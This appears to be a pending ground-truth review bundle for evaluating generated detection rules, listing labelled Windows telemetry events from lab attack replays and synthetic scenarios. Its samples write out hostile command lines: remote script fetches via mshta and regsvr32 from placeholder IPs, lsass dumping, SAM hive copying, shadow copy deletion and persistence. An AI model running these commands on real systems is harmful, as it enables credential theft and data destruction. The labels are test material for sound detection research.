# SIGMAGEN SIED V1 — Researcher Ground-Truth Review Bundle (57 Events)

**Status:** `PENDING_RESEARCHER_REVIEW` (Zero auto-approved labels).  
**Note:** Public cases originate from laboratory attack replay telemetry (`OTRF/Security-Datasets` MIT, `splunk/attack_data` Apache-2.0), NOT real-world enterprise incident telemetry. Unknown and cross-logsource events remain `UNKNOWN` and are never treated as True Negatives.

## pub_01_otrf_bitsadmin_download (`PUBLIC_TELEMETRY` | `process_creation`)
- **Description:** Observed bitsadmin.exe transfer downloading remote script to Temp.
- **Generation Evidence (`E_gen`):** PUB01_GEN_01: C:\Windows\System32\bitsadmin.exe | bitsadmin.exe  /transfer /Download /priority Foreground https://raw.githubusercontent.com/

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB01_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\svchost.exe", "CommandLine": "C:\\windows\\System32\\svchost.e` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Standard svchost.exe BITS service host process. | None identified; verify independently against scenario semantics. | `PENDING` |
| `PUB01_EVAL_02` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\Explorer.EXE", "TargetObject": "HKU\\S-1-5-21-3940915590-64593676-14140` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | Explorer FeatureUsage registry update (non-process_creation). | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |
| `PUB01_EVAL_03` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\Explorer.EXE", "TargetObject": "HKU\\S-1-5-21-3940915590-64593676-14140` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | Explorer UserAssist registry update (non-process_creation). | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## pub_02_otrf_netsh_firewall (`PUBLIC_TELEMETRY` | `process_creation`)
- **Description:** Observed netsh.exe modifying Windows Defender Firewall rules for port 450.
- **Generation Evidence (`E_gen`):** PUB02_GEN_01: C:\Windows\System32\netsh.exe | netsh  advfirewall firewall add rule name="atomic testing" action=allow dir=in protocol=TC

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB02_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\netsh.exe", "CommandLine": "netsh  advfirewall firewall delete` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Second netsh.exe firewall rule modification (delete rule) from same scenario. | Uses 'delete rule' instead of 'add rule'; requires behavior-level abstraction. | `PENDING` |
| `PUB02_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\svchost.exe", "CommandLine": "C:\\windows\\system32\\svchost.e` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Standard svchost.exe gpsvc service host. | None identified; verify independently against scenario semantics. | `PENDING` |
| `PUB02_EVAL_03` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\Explorer.EXE", "TargetObject": "HKU\\S-1-5-21-3940915590-64593676-14140` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | Explorer UserAssist registry background event. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## pub_03_otrf_esentutl_sam_copy (`PUBLIC_TELEMETRY` | `process_creation`)
- **Description:** Observed esentutl.exe copying SAM hive from VSS shadow copy.
- **Generation Evidence (`E_gen`):** PUB03_GEN_01: C:\Windows\System32\esentutl.exe | esentutl.exe  /y /vss C:\windows/system32/config/SAM /d C:\ProgramData\SAM

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB03_EVAL_01` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\System32\\svchost.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Win` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | svchost.exe VFUProvider StartTime registry write. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |
| `PUB03_EVAL_02` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\system32\\svchost.exe", "TargetObject": "\\REGISTRY\\A\\{0ef83136-a15f-` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | svchost.exe InventoryDriverPackage WritePermissionsCheck. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## pub_04_otrf_psh_httplistener (`PUBLIC_TELEMETRY` | `dns_query`)
- **Description:** Observed powershell.exe issuing DNS query for WORKSTATION5 during HTTP listener setup.
- **Generation Evidence (`E_gen`):** PUB04_GEN_01: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | WORKSTATION5

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB04_EVAL_01` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\Explorer.EXE", "TargetObject": "HKU\\S-1-5-21-3940915590-64593676-14140` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | Explorer UserAssist registry event in capture. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |
| `PUB04_EVAL_02` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\System32\\svchost.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Win` | `UNKNOWN` | `WRONG_LOGSOURCE_BACKGROUND` | `False` | svchost.exe VFUProvider StartTime registry event in capture. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## pub_05_splunk_schtasks (`PUBLIC_TELEMETRY` | `process_creation`)
- **Description:** Observed schtasks.exe /Create configuring scheduled task persistence.
- **Generation Evidence (`E_gen`):** PUB05_GEN_01: C:\Windows\System32\schtasks.exe | "C:\Windows\System32\schtasks.exe"  /Create /F /TN "Disk Diag" /TR "explorer.exe C:\Users\

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB05_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": "\"C:\\Windows\\System32\\schtas` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Second schtasks.exe /Create variant (SoundIentifier / wmic) in same capture. | None identified; verify independently against scenario semantics. | `PENDING` |
| `PUB05_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Program Files\\SplunkUniversalForwarder\\bin\\splunk-MonitorNoHandle.exe", "Comma` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign SplunkUniversalForwarder helper process in capture. | Benign forwarder helper in lab VM; not general enterprise background. | `PENDING` |
| `PUB05_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Program Files\\SplunkUniversalForwarder\\bin\\splunk-admon.exe", "CommandLine": "` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign SplunkUniversalForwarder helper process in capture. | Benign forwarder helper in lab VM; not general enterprise background. | `PENDING` |

## pub_06_otrf_registry_run_key (`PUBLIC_TELEMETRY` | `registry_event`)
- **Description:** Observed powershell.exe setting HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater.
- **Generation Evidence (`E_gen`):** PUB06_GEN_01: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB06_EVAL_01` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\system32\\svchost.exe", "TargetObject": "HKLM\\System\\CurrentControlSe` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | svchost.exe updating W32Time\Config\LastKnownGoodTime. | None identified; verify independently against scenario semantics. | `PENDING` |
| `PUB06_EVAL_02` | `registry_event` | `{"EventID": 13, "Image": "C:\\windows\\System32\\svchost.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Win` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | svchost.exe updating VFUProvider\StartTime. | None identified; verify independently against scenario semantics. | `PENDING` |

## pub_07_splunk_encoded_powershell (`PUBLIC_TELEMETRY` | `process_creation`)
- **Description:** Observed powershell.exe invoked with -Exec bypass -enc base64 command.
- **Generation Evidence (`E_gen`):** PUB07_GEN_01: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | powershell.exe  -Exec bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACIASABlAGwAbABvACAAVwBvAHIA

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB07_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Program Files\\SplunkUniversalForwarder\\bin\\splunk-netmon.exe", "CommandLine": ` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign SplunkUniversalForwarder splunk-netmon.exe process. | Benign forwarder helper in lab VM; not general enterprise background. | `PENDING` |
| `PUB07_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Program Files\\SplunkUniversalForwarder\\bin\\splunk-powershell.exe", "CommandLin` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign SplunkUniversalForwarder splunk-powershell.exe helper. | Benign forwarder helper in lab VM; not general enterprise background. | `PENDING` |
| `PUB07_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Program Files\\SplunkUniversalForwarder\\bin\\splunk-regmon.exe", "CommandLine": ` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign SplunkUniversalForwarder splunk-regmon.exe helper. | Benign forwarder helper in lab VM; not general enterprise background. | `PENDING` |

## pub_08_splunk_rundll32_temp_dll (`PUBLIC_TELEMETRY` | `process_creation`)
- **Description:** Observed rundll32.exe loading tmp12345.dll from AppData\Local\Temp.
- **Generation Evidence (`E_gen`):** PUB08_GEN_01: C:\Windows\System32\rundll32.exe | rundll32.exe  C:\Users\ADMINI~1\AppData\Local\Temp\tmp12345.dll,MessageBoxThread

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `PUB08_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe  C:\\Users\\ADMINI` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Second rundll32.exe invocation of tmp12345.dll without ,MessageBoxThread export. | Omits ',MessageBoxThread' export; tests over-specific CommandLine match. | `PENDING` |

## syn_01_certutil_decode (`SYNTHETIC_CONTROLLED` | `process_creation`)
- **Description:** Inert synthetic scenario: certutil.exe used to decode an encoded payload on disk.
- **Generation Evidence (`E_gen`):** SYN01_GEN_01: C:\Windows\System32\certutil.exe | certutil.exe -decode C:\Temp\payload.b64 C:\Temp\payload.bin; SYN01_GEN_02: C:\Windows\System32\certutil.exe | certutil.exe -decode C:\Users\Public\stage.txt C:\Users\Public\stage.dll

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN01_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decode C:\\Temp\\` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of generation observation SYN01_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN01_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -f -decode C:\\Pro` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen variant adding -f flag and different path. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN01_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decodehex C:\\Tem` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen variant using -decodehex. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN01_EVAL_04` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -verifyCTL C:\\Tem` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Legitimate certificate trust list verification. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN01_EVAL_05` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\svchost.exe", "CommandLine": "C:\\Windows\\System32\\svchost.e` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Routine Windows service host execution. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN01_EVAL_06` | `file_event` | `{"EventID": 11, "Image": "C:\\Windows\\System32\\certutil.exe", "TargetFilename": "C:\\Temp\\payload.bin"}` | `UNKNOWN` | `BOUNDARY_WRONG_LOGSOURCE` | `False` | File creation event rather than process_creation. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_02_mshta_remote_hta (`SYNTHETIC_CONTROLLED` | `process_creation`)
- **Description:** Inert synthetic scenario: mshta.exe fetching and executing a remote HTA script.
- **Generation Evidence (`E_gen`):** SYN02_GEN_01: C:\Windows\System32\mshta.exe | mshta.exe http://198.51.100.42/update.hta; SYN02_GEN_02: C:\Windows\SysWOW64\mshta.exe | mshta.exe https://198.51.100.42/loader.hta

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN02_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://198.51.100.42/upd` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of SYN02_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN02_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe javascript:a=GetObject('` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen mshta javascript/GetObject variant. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN02_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe C:\\Program Files\\CorpA` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Legitimate local corporate HTA help viewer. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN02_EVAL_04` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\notepad.exe", "CommandLine": "notepad.exe C:\\Users\\alice\\no` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign text editor launch. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN02_EVAL_05` | `network_connection` | `{"EventID": 3, "Image": "C:\\Windows\\System32\\mshta.exe", "DestinationIp": "198.51.100.42"}` | `UNKNOWN` | `BOUNDARY_WRONG_LOGSOURCE` | `False` | Network connection event rather than process_creation. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_03_regsvr32_squiblydoo (`SYNTHETIC_CONTROLLED` | `process_creation`)
- **Description:** Inert synthetic scenario: regsvr32.exe loading remote scriptlet via scrobj.dll.
- **Generation Evidence (`E_gen`):** SYN03_GEN_01: C:\Windows\System32\regsvr32.exe | regsvr32.exe /s /n /u /i:http://198.51.100.55/calc.sct scrobj.dll; SYN03_GEN_02: C:\Windows\SysWOW64\regsvr32.exe | regsvr32.exe /s /u /i:https://198.51.100.55/init.sct scrobj.dll

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN03_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\regsvr32.exe", "CommandLine": "regsvr32.exe /s /n /u /i:http:/` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of SYN03_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN03_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\regsvr32.exe", "CommandLine": "regsvr32 /u /n /i:C:\\Temp\\loc` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen local .sct scriptlet variant. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN03_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\regsvr32.exe", "CommandLine": "regsvr32.exe /s C:\\Windows\\Sy` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Standard silent DLL registration without scrobj.dll. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN03_EVAL_04` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\msiexec.exe", "CommandLine": "msiexec.exe /i C:\\Temp\\app.msi` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign Windows Installer execution. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN03_EVAL_05` | `process_creation` | `{"EventID": 1, "CommandLine": "regsvr32.exe /s /n /u"}` | `UNKNOWN` | `BOUNDARY_MISSING_FIELD` | `True` | Missing Image field boundary record. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_04_lsass_procdump (`SYNTHETIC_CONTROLLED` | `process_creation`)
- **Description:** Inert synthetic scenario: procdump.exe targeting lsass.exe to dump credentials.
- **Generation Evidence (`E_gen`):** SYN04_GEN_01: C:\Tools\procdump.exe | procdump.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp; SYN04_GEN_02: C:\Users\Public\procdump64.exe | procdump64.exe -ma lsass.exe C:\ProgramData\mem.dmp

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN04_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Tools\\procdump.exe", "CommandLine": "procdump.exe -accepteula -ma lsass.exe C:\\` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of SYN04_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN04_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Temp\\pd.exe", "CommandLine": "pd.exe -accepteula -ma lsass C:\\Temp\\out.dmp"}` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Renamed procdump binary targeting lsass. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN04_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Tools\\procdump.exe", "CommandLine": "procdump.exe -accepteula -ma w3wp.exe C:\\T` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Legitimate IIS worker dump for crash diagnostics. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN04_EVAL_04` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\tasklist.exe", "CommandLine": "tasklist.exe /svc"}` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Routine service enumeration. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN04_EVAL_05` | `file_event` | `{"EventID": 11, "Image": "C:\\Tools\\procdump.exe", "TargetFilename": "C:\\Temp\\lsass.dmp"}` | `UNKNOWN` | `BOUNDARY_WRONG_LOGSOURCE` | `False` | File creation event rather than process_creation. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_05_wmic_shadowcopy_delete (`SYNTHETIC_CONTROLLED` | `process_creation`)
- **Description:** Inert synthetic scenario: wmic.exe deleting Volume Shadow Copies.
- **Generation Evidence (`E_gen`):** SYN05_GEN_01: C:\Windows\System32\wbem\WMIC.exe | wmic.exe shadowcopy delete /nointeractive; SYN05_GEN_02: C:\Windows\System32\wbem\WMIC.exe | wmic shadowcopy delete

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN05_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic.exe shadowcopy delete /n` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of SYN05_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN05_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic.exe /node:localhost shad` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen variant with /node:localhost. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN05_EVAL_03` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic.exe qfe list brief"}` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign patch inventory query. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN05_EVAL_04` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\vssadmin.exe", "CommandLine": "vssadmin.exe list shadows"}` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Read-only shadow copy listing. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN05_EVAL_05` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe"}` | `UNKNOWN` | `BOUNDARY_MISSING_FIELD` | `True` | Missing CommandLine boundary record. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_06_dns_dga_beacon (`SYNTHETIC_CONTROLLED` | `dns_query`)
- **Description:** Inert synthetic scenario: powershell.exe issuing DNS lookup for synthetic C2 domain.
- **Generation Evidence (`E_gen`):** SYN06_GEN_01: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | c2-beacon-test.example.invalid; SYN06_GEN_02: C:\Windows\System32\cmd.exe | c2-beacon-test.example.invalid

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN06_EVAL_01` | `dns_query` | `{"EventID": 22, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "QueryName": "c2-be` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of SYN06_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN06_EVAL_02` | `dns_query` | `{"EventID": 22, "Image": "C:\\Windows\\System32\\rundll32.exe", "QueryName": "stage2.c2-beacon-test.example.in` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen subdomain beacon from rundll32.exe. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN06_EVAL_03` | `dns_query` | `{"EventID": 22, "Image": "C:\\Program Files\\Edge\\msedge.exe", "QueryName": "docs.microsoft.com"}` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign browser DNS query. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN06_EVAL_04` | `dns_query` | `{"EventID": 22, "Image": "C:\\Windows\\System32\\svchost.exe", "QueryName": "time.windows.com"}` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign Windows time sync DNS query. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN06_EVAL_05` | `network_connection` | `{"EventID": 3, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "DestinationIp": "19` | `UNKNOWN` | `BOUNDARY_WRONG_LOGSOURCE` | `False` | Network connection event rather than dns_query. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_07_startup_folder_drop (`SYNTHETIC_CONTROLLED` | `file_event`)
- **Description:** Inert synthetic scenario: script engine dropping payload into Windows Startup folder.
- **Generation Evidence (`E_gen`):** SYN07_GEN_01: C:\Windows\System32\wscript.exe | C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\updater.vbs; SYN07_GEN_02: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\sync.bat

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN07_EVAL_01` | `file_event` | `{"EventID": 11, "Image": "C:\\Windows\\System32\\wscript.exe", "TargetFilename": "C:\\Users\\alice\\AppData\\R` | `ATTACK` | `EXACT_REPEAT_POSITIVE` | `True` | Exact repeat of SYN07_GEN_01. | Exact field repeat of E_gen; tests compilation/replay, NOT generalization. | `PENDING` |
| `SYN07_EVAL_02` | `file_event` | `{"EventID": 11, "Image": "C:\\Windows\\System32\\cmd.exe", "TargetFilename": "C:\\Users\\bob\\AppData\\Roaming` | `ATTACK` | `UNSEEN_POSITIVE_VARIANT` | `True` | Unseen user & .lnk file dropped in Startup folder. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN07_EVAL_03` | `file_event` | `{"EventID": 11, "Image": "C:\\Windows\\System32\\wscript.exe", "TargetFilename": "C:\\Users\\alice\\AppData\\L` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign Temp log write. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN07_EVAL_04` | `file_event` | `{"EventID": 11, "Image": "C:\\Program Files\\CorpApp\\installer.exe", "TargetFilename": "C:\\Program Files\\Co` | `BENIGN` | `BENIGN_NEGATIVE` | `True` | Benign application install file write. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN07_EVAL_05` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\wscript.exe", "CommandLine": "wscript.exe C:\\Temp\\a.vbs"}` | `UNKNOWN` | `BOUNDARY_WRONG_LOGSOURCE` | `False` | Process creation event rather than file_event. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |

## syn_08_insufficient_evidence_ctrl (`SYNTHETIC_CONTROLLED` | `unknown`)
- **Description:** Generic user report of slow workstation performance; zero observed telemetry or indicators.
- **Generation Evidence (`E_gen`):** NONE (Insufficient-Evidence Abstention Control)

| Event UID | Logsource | Key Normalized Fields | Proposed Label | Variant Class | Same Logsource | Justification | Ambiguity | Decision |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `SYN08_EVAL_01` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\svchost.exe", "CommandLine": "C:\\Windows\\System32\\svchost.e` | `BENIGN` | `BENIGN_NEGATIVE` | `False` | Routine service host; abstention control must not fire. | None identified; verify independently against scenario semantics. | `PENDING` |
| `SYN08_EVAL_02` | `process_creation` | `{"EventID": 1, "Image": "C:\\Windows\\System32\\taskmgr.exe", "CommandLine": "taskmgr.exe"}` | `UNKNOWN` | `BOUNDARY_INSUFFICIENT_CONTEXT` | `False` | Ambiguous admin/user tool. | Cross-logsource or missing-field boundary; must NOT count as TN. | `PENDING` |
